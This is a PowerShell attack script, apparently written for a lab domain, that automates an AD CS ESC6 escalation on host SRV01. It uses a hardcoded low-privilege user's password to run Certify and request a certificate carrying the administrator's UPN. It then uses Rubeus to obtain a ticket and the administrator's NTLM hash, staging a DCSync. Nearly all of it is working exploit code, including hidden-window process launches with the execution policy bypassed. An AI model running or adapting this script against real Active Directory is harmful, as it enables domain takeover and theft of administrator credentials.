<#
W3C-04-srv01-esc6-windows.ps1
Wave 3 block 3, ESC6 Windows path.

Runs on SRV01 as the local Administrator. Everything that needs alice's
identity runs through Start-Process -Credential (CreateProcessWithLogonW).

  1. as LAB\alice: Certify request, template User, --upn administrator@lab.local
     (the CA has EDITF_ATTRIBUTESUBJECTALTNAME2 set, so the UPN lands in the SAN)
  2. as Administrator: Rubeus asktgt as administrator with that certificate
  3. proof: print the NT hash Rubeus returns; DCSync is run from Kali with it
#>

param(
    [string]$Mac,
    [string]$UserName = 'LAB\alice',
    [string]$Password = 'P@ssw0rd-alice',
    [string]$Template = 'User',
    [string]$Upn = 'administrator@lab.local',
    [string]$TargetUser = 'administrator',
    [int]$Attempts = 6
)

$ErrorActionPreference = 'Continue'
$work = 'C:\lab\w3c\esc6'
New-Item -ItemType Directory -Force -Path $work | Out-Null
$log = "$work\attack-windows.txt"
function T { param([string]$s) $s | Tee-Object -FilePath $log -Append }

"### ESC6 Windows transcript, $(Get-Date -Format 'dd/MM/yyyy HH:mm:ss') local" | Set-Content -Path $log -Encoding UTF8
T "host: $env:COMPUTERNAME"

$cred = New-Object System.Management.Automation.PSCredential(
    $UserName, (ConvertTo-SecureString $Password -AsPlainText -Force))

function Invoke-AsAlice {
    param([string]$Body, [string]$Name)
    $file = "$work\$Name.ps1"
    Set-Content -Path $file -Value $Body -Encoding ASCII
    $p = Start-Process -FilePath 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' `
        -Credential $cred -LoadUserProfile -WindowStyle Hidden -PassThru -Wait `
        -ArgumentList @('-NoProfile','-NonInteractive','-ExecutionPolicy','Bypass','-File',$file)
    return $p.ExitCode
}

T ''
T '########## 1. as LAB\alice: Certify request, User template, SAN UPN ##########'
T "`$ Certify.exe request --ca CA01.lab.local\LAB-CA01-CA --template $Template --upn $Upn"
$b64 = $null
for ($i = 1; $i -le $Attempts; $i++) {
    Remove-Item "$work\certify.txt" -ErrorAction SilentlyContinue
    $body = @"
& C:\tools\Certify.exe request --ca CA01.lab.local\LAB-CA01-CA --template $Template --upn $Upn --out-file $work\certify.txt
'exit=' + `$LASTEXITCODE | Add-Content $work\certify.exit.txt
"@
    $null = Invoke-AsAlice -Body $body -Name 'alice-certify'
    $out = if (Test-Path "$work\certify.txt") { Get-Content "$work\certify.txt" -Raw } else { '' }
    ($out -split "`r?`n" | Where-Object { $_ -notmatch '^[A-Za-z0-9+/=]{400,}$' -and $_.Trim() -ne '' }) | ForEach-Object { T "  $_" }
    $b64 = ($out -split "`r?`n" | Where-Object { $_ -match '^[A-Za-z0-9+/=]{400,}$' } | Select-Object -First 1)
    if ($b64) { T "  (PFX base64 length $($b64.Length), attempt $i)"; break }
    Start-Sleep -Seconds 8
}

if ($b64) {
    T ''
    T '########## 2. Rubeus asktgt as administrator ##########'
    T "`$ Rubeus.exe asktgt /user:$TargetUser /domain:lab.local /certificate:<base64> /getcredentials /nowrap"
    $rub = & C:\tools\Rubeus.exe asktgt /user:$TargetUser /domain:lab.local /certificate:$b64 /getcredentials /nowrap 2>&1
    ($rub | Where-Object { $_ -notmatch '^[A-Za-z0-9+/=]{200,}$' }) | ForEach-Object { T "$_" }
    $hash = ($rub | Select-String -Pattern 'NTLM\s*:\s*([0-9a-f]{32})' -AllMatches)
    if ($hash) { T "  NTLM hash captured for the Kali DCSync step" }
} else {
    T 'FAIL: no certificate returned by Certify'
}

'RESULT: ESC6_WINDOWS_DONE'
